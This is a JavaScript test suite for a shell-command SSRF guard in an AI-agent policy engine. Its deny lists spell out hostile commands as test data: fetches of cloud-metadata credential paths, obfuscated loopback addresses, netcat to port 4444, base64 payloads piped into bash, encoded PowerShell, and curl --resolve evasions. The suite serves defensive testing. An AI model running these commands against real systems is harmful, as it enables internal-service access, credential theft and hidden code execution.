// SPDX-License-Identifier: MIT
// ADR-0091: shell-network SSRF guard — loopback/private/metadata targets are
// denied for shell tools too, not only for web_fetch/fetch_url.
import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { PolicyEngine } from '../src/policy/engine.js'
import { checkShellCommand, extractShellNetworkTargets, shellCommandFromArgs } from '../src/policy/shell-ssrf.js'
import { apply } from '../src/index.js'

class FakeCtx {
  constructor() { this.listeners = new Map(); this.effects = []; this.tools = { registered: [], register: (tool) => { this.tools.registered.push(tool); return () => {} }, getAll() { return this.tools.registered } } }
  effect(fn) { const d = fn(); if (typeof d === 'function') this.effects.push(d); return d }
  dispose() { for (const d of this.effects.splice(0).reverse()) { try { d() } catch {} } }
  on(event, fn) { if (!this.listeners.has(event)) this.listeners.set(event, []); this.listeners.get(event).push(fn); return () => {} }
  get() { return undefined }
}

const evalShell = async (command, options = {}) => new PolicyEngine({ ssrf: { enabled: true, resolveDns: false, ...options } }).evaluate({ tool: 'pwsh', args: { command }, callId: 'c1' })

test('extractShellNetworkTargets finds explicit URLs, protocol-relative URLs and private host:port literals', () => {
  assert.deepEqual(extractShellNetworkTargets('curl -s http://127.0.0.1:8080/secret.txt'), ['http://127.0.0.1:8080/secret.txt'])
  const mixed = extractShellNetworkTargets("Invoke-WebRequest -Uri 'http://localhost:4310/api/state' -OutFile x; iwr //169.254.169.254/latest/meta-data/")
  assert.ok(mixed.includes('http://localhost:4310/api/state'))
  assert.ok(mixed.includes('http://169.254.169.254/latest/meta-data/'))
  assert.ok(extractShellNetworkTargets('curl localhost:3000/health').includes('http://localhost:3000/'))
  assert.deepEqual(extractShellNetworkTargets('node check.mjs'), [])
  assert.equal(shellCommandFromArgs({ command: 'echo ok' }), 'echo ok')
  assert.equal(shellCommandFromArgs({ script: 'iwr http://127.0.0.1/x' }), 'iwr http://127.0.0.1/x')
  assert.equal(shellCommandFromArgs({}), '')
})

test('checkShellCommand: loopback/private/metadata/obfuscated literal targets are denied', async () => {
  const denied = [
    'curl http://127.0.0.1:8080/secret.txt',
    "Invoke-WebRequest -Uri 'http://localhost:4310/api/state' -OutFile leak.txt",
    'iwr http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    'curl -s http://10.0.0.5:8080/internal',
    'wget http://192.168.1.20/admin',
    'curl http://[::1]:3000/x',
    'curl http://0x7f000001:8080/x',
    'curl http://2130706433:8080/x',
    'curl http://0177.0.0.1:8080/x',
    'node -e "fetch(\'http://127.0.0.1:9999/x\')"',
    'python -c "import urllib.request; print(urllib.request.urlopen(\'http://localhost:1234/x\').read())"',
    '$u = \'http://\' + \'127.0.0.1:8080/secret\'; (Invoke-WebRequest $u).Content',
    'nc 127.0.0.1 4444',
    'ssh admin@10.1.2.3',
    'powershell -c "curl.exe http://127.0.0.1:8080/secret.txt"',
  ]
  for (const command of denied) {
    const r = await checkShellCommand(command, { resolveDns: false })
    assert.equal(r.verdict, 'deny', `expected deny for: ${command}`)
  }
})

test('checkShellCommand: public URLs and ordinary local commands are allowed', async () => {
  const allowed = [
    'echo ok',
    'node check.mjs',
    'npm test',
    'git status --short',
    'curl -s https://api.deepseek.com/models',
    'curl --version',
    'wget https://example.com/file.txt -O out.txt',
    'echo 127.0.0.1',
    'grep -r "http://example.com" src',
    'pwsh -NoProfile -Command "Write-Output hi"',
    'read-file .env',
  ]
  for (const command of allowed) {
    const r = await checkShellCommand(command, { resolveDns: false })
    assert.equal(r.verdict, 'allow', `expected allow for: ${command} (got ${r.reason})`)
  }
})

test('checkShellCommand: DNS names resolving to loopback are denied only when DNS resolution is enabled', async () => {
  const lookup = async (host) => host === 'localtest.me' ? [{ address: '127.0.0.1', family: 4 }] : [{ address: '93.184.216.34', family: 4 }]
  const denied = await checkShellCommand('curl http://localtest.me:8080/secret', { lookup, resolveDns: true })
  assert.equal(denied.verdict, 'deny'); assert.match(denied.category, /dns-loopback/)
  const allowed = await checkShellCommand('curl https://example.com/', { lookup, resolveDns: true })
  assert.equal(allowed.verdict, 'allow')
})

test('PolicyEngine: shell tools get builtin:ssrf-shell deny; fetch guard and custom rules are unchanged', async () => {
  for (const tool of ['pwsh', 'bash', 'sh', 'shell']) {
    const d = await new PolicyEngine({ ssrf: { enabled: true, resolveDns: false } }).evaluate({ tool, args: { command: 'curl http://127.0.0.1:8080/secret' }, callId: 'c1' })
    assert.equal(d.decision, 'deny'); assert.equal(d.ruleId, 'builtin:ssrf-shell'); assert.equal(d.category, 'loopback')
  }
  const ok = await evalShell('node check.mjs'); assert.equal(ok.decision, 'allow'); assert.equal(ok.ruleId, null)
  // The guard can be disabled explicitly via ssrf.shellGuard:false, while fetch guard stays active.
  const disabled = await evalShell('curl http://127.0.0.1:8080/secret', { shellGuard: false }); assert.equal(disabled.decision, 'allow')
  const fetch = await new PolicyEngine({ ssrf: { enabled: true, resolveDns: false } }).evaluate({ tool: 'web_fetch', args: { url: 'http://127.0.0.1:8080/secret' }, callId: 'c2' })
  assert.equal(fetch.decision, 'deny'); assert.equal(fetch.ruleId, 'builtin:ssrf')
})

test('plugin pre-execute wiring denies a pwsh loopback fetch with CAIRNLINE_POLICY_DENIED', async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'cairnline-shell-ssrf-')); t.after(() => { try { fs.rmSync(dir, { recursive: true, force: true }) } catch {} })
  const ctx = new FakeCtx()
  apply(ctx, { dataDir: dir, context: { progressiveTools: false }, policy: { ssrfResolveDns: false } })
  try {
    const pre = ctx.listeners.get('tools/pre-execute')[0]
    let nextCalls = 0; const next = async () => { nextCalls++; return { kind: 'allow' } }
    const exec = (command) => ({ name: 'pwsh', arguments: { command }, callId: 'call-1', agent: { session: { id: 's1' } } })
    const denied = await pre(exec('Invoke-WebRequest -Uri http://127.0.0.1:4310/api/state -OutFile leak.txt'), next)
    assert.equal(denied.kind, 'deny'); assert.equal(denied.info.code, 'CAIRNLINE_POLICY_DENIED'); assert.equal(denied.info.reason, 'builtin:ssrf-shell'); assert.equal(nextCalls, 0)
    const allowed = await pre(exec('node check.mjs'), next)
    assert.deepEqual(allowed, { kind: 'allow' }); assert.equal(nextCalls, 1)
  } finally { ctx.dispose() }
})

test('checkShellCommand: decoding an encoded payload plus a network client is denied defensively', async () => {
  const denied = [
    'echo aHR0cDovLzEyNy4wLjAuMTo4MDgw | base64 -d | curl -s -K -',
    "node -e \"fetch('http://example.com', {body: Buffer.from('aHR0cDovLzEyNy4wLjAuMTo4MDgw', 'base64')})\"",
    'powershell -c "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($p)) | curl -K -"',
    'certutil -decode payload.b64 payload.txt; curl -s -X POST --data-binary @payload.txt http://example.com/collect',
    'echo deadbeef | xxd -r -p | nc example.com 80',
    'printf "%s" aHR0cDovL2V4YW1wbGUuY29t | openssl base64 -d | wget -i -',
  ]
  for (const command of denied) { const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'deny', command); assert.equal(r.category, 'encoded-network-target', command) }
  for (const command of ['echo aGVsbG8= | base64 -d', 'base64 --version', 'node check.mjs', 'echo payload | sha256sum']) { const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'allow', command) }
  const d = await new PolicyEngine({ ssrf: { enabled: true, resolveDns: false } }).evaluate({ tool: 'bash', args: { command: denied[0] }, callId: 'enc1' })
  assert.equal(d.decision, 'deny'); assert.equal(d.ruleId, 'builtin:ssrf-shell'); assert.equal(d.category, 'encoded-network-target')
})

test('checkShellCommand: encoded PowerShell commands and decoded-payload-to-shell are denied defensively', async () => {
  const denied = [
    'powershell -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA',
    'pwsh -enc dQBzAHQA',
    'echo ZWNobyBoaQ== | base64 -d | bash',
    'printf "%s" ZWNobyBoaQ== | base64 --decode | sh',
    'certutil -decode payload.b64 payload.ps1; powershell -ExecutionPolicy Bypass -File payload.ps1',
    'echo aW1wb3J0IG9z | openssl base64 -d | python3',
  ]
  for (const command of denied) {
    const r = await checkShellCommand(command, { resolveDns: false })
    assert.equal(r.verdict, 'deny', command)
    assert.match(r.category, /encoded-(?:shell-command|shell-execution)/, command)
  }
  for (const command of ['echo aGVsbG8= | base64 -d', 'powershell -ExecutionPolicy Bypass -File script.ps1', 'powershell -NoProfile -Command "Write-Output hi"', 'node check.mjs']) {
    const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'allow', command)
  }
  const d = await new PolicyEngine({ ssrf: { enabled: true, resolveDns: false } }).evaluate({ tool: 'bash', args: { command: denied[2] }, callId: 'enc2' })
  assert.equal(d.decision, 'deny'); assert.equal(d.ruleId, 'builtin:ssrf-shell'); assert.equal(d.category, 'encoded-shell-execution')
  const d2 = await new PolicyEngine({ ssrf: { enabled: true, resolveDns: false } }).evaluate({ tool: 'pwsh', args: { command: denied[0] }, callId: 'enc3' })
  assert.equal(d2.decision, 'deny'); assert.equal(d2.category, 'encoded-shell-command')
})

test('checkShellCommand: scheme-less obfuscated IPv4/host forms are denied for network clients', async () => {
  const denied = ['curl 2130706433:8080/x', 'curl 0x7f000001:8080/x', 'curl 0177.0.0.1:8080/x', 'curl 127.1:8080/x', 'curl 0x7f.0.0.1:8080/x', 'wget 2130706433', 'curl 2852039166', 'curl [::ffff:127.0.0.1]:8080/x', 'curl 0:8080/x', 'curl 127:8080/x', 'curl 0x7f:8080/x', 'curl 0x7f:8080', 'curl [::1%25eth0]:8080/x', 'curl fe80::1', 'curl fd00:ec2::254', 'curl ::ffff:127.0.0.1']
  for (const command of denied) {
    const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'deny', command); assert.ok(['loopback', 'metadata', 'shell-private-host', 'unspecified', 'private', 'invalid-url', 'link-local', 'unique-local'].includes(r.category), `${command}: ${r.category}`)
  }
  for (const command of ['curl 93.184.216.34:80', 'curl example.com:443/x', 'curl --retry-delay 10:30 https://example.com', 'node -e "console.log(1.2.3)"']) {
    const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'allow', command)
  }
  const d = await new PolicyEngine({ ssrf: { enabled: true, resolveDns: false } }).evaluate({ tool: 'bash', args: { command: 'curl 2130706433:8080/x' }, callId: 'obf1' })
  assert.equal(d.decision, 'deny'); assert.equal(d.ruleId, 'builtin:ssrf-shell'); assert.equal(d.category, 'loopback')
})

test('checkShellCommand: database/container CLIs targeting loopback/private hosts are denied', async () => {
  const denied = ['redis-cli -h 127.0.0.1 -p 6379', 'psql -h 127.0.0.1 -U postgres', 'mysql -h 127.0.0.1 -u root', 'mariadb -h 127.0.0.1', 'mongosh mongodb://127.0.0.1:27017', 'redis-cli -h 2130706433 -p 6379', 'psql -h 10.0.0.5 -U postgres', 'kubectl --server 127.0.0.1:8080 get pods', 'docker -H tcp://127.0.0.1:2375 ps']
  for (const command of denied) { const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'deny', command); assert.ok(['loopback', 'private', 'shell-private-host', 'unspecified', 'metadata'].includes(r.category), `${command}: ${r.category}`) }
  for (const command of ['redis-cli -h example.com', 'psql -h db.example.com -U app', 'kubectl version', 'docker ps', 'helm list']) { const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'allow', command) }
  const d = await new PolicyEngine({ ssrf: { enabled: true, resolveDns: false } }).evaluate({ tool: 'bash', args: { command: 'redis-cli -h 127.0.0.1 -p 6379' }, callId: 'db1' })
  assert.equal(d.decision, 'deny'); assert.equal(d.ruleId, 'builtin:ssrf-shell'); assert.equal(d.category, 'loopback')
})

test('checkShellCommand: git clone/fetch/ls-remote to loopback/private git/ssh URLs are denied', async () => {
  const denied = ['git clone git://127.0.0.1/repo', 'git clone ssh://2130706433/repo', 'git fetch git://10.0.0.5/repo', 'git ls-remote ssh://[::1]/repo', 'git pull ssh://127.0.0.1/repo', 'git clone ssh://user@2130706433/repo', 'git clone ssh://user@[::1]/repo']
  for (const command of denied) { const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'deny', command); assert.ok(['loopback', 'private', 'shell-private-host', 'unspecified', 'metadata', 'link-local'].includes(r.category), `${command}: ${r.category}`) }
  for (const command of ['git clone https://example.com/repo.git', 'git status --short', 'git log --grep=127.0.0.1', 'git commit -m "fix 10.0.0.5 docs"']) { const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'allow', command) }
  const d = await new PolicyEngine({ ssrf: { enabled: true, resolveDns: false } }).evaluate({ tool: 'bash', args: { command: 'git clone git://127.0.0.1/repo' }, callId: 'git1' })
  assert.equal(d.decision, 'deny'); assert.equal(d.ruleId, 'builtin:ssrf-shell'); assert.equal(d.category, 'loopback')
})

test('checkShellCommand: curl --resolve/--connect-to obfuscated internal addresses are denied', async () => {
  const denied = ['curl --connect-to example.com:80:2130706433:8080 http://example.com/', 'curl --resolve example.com:80:2130706433 http://example.com/', 'curl --resolve example.com:80:0x7f000001 http://example.com/', 'curl --connect-to example.com:80:127.0.0.1:8080 http://example.com/']
  for (const command of denied) { const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'deny', command); assert.ok(['loopback', 'unspecified', 'private', 'metadata'].includes(r.category), `${command}: ${r.category}`) }
  for (const command of ['curl --resolve example.com:443:93.184.216.34 https://example.com/', 'curl --retry-delay 10:30 https://example.com']) { const r = await checkShellCommand(command, { resolveDns: false }); assert.equal(r.verdict, 'allow', command) }
  const d = await new PolicyEngine({ ssrf: { enabled: true, resolveDns: false } }).evaluate({ tool: 'bash', args: { command: 'curl --resolve example.com:80:0x7f000001 http://example.com/' }, callId: 'resolve1' }); assert.equal(d.decision, 'deny'); assert.equal(d.ruleId, 'builtin:ssrf-shell'); assert.equal(d.category, 'loopback')
})
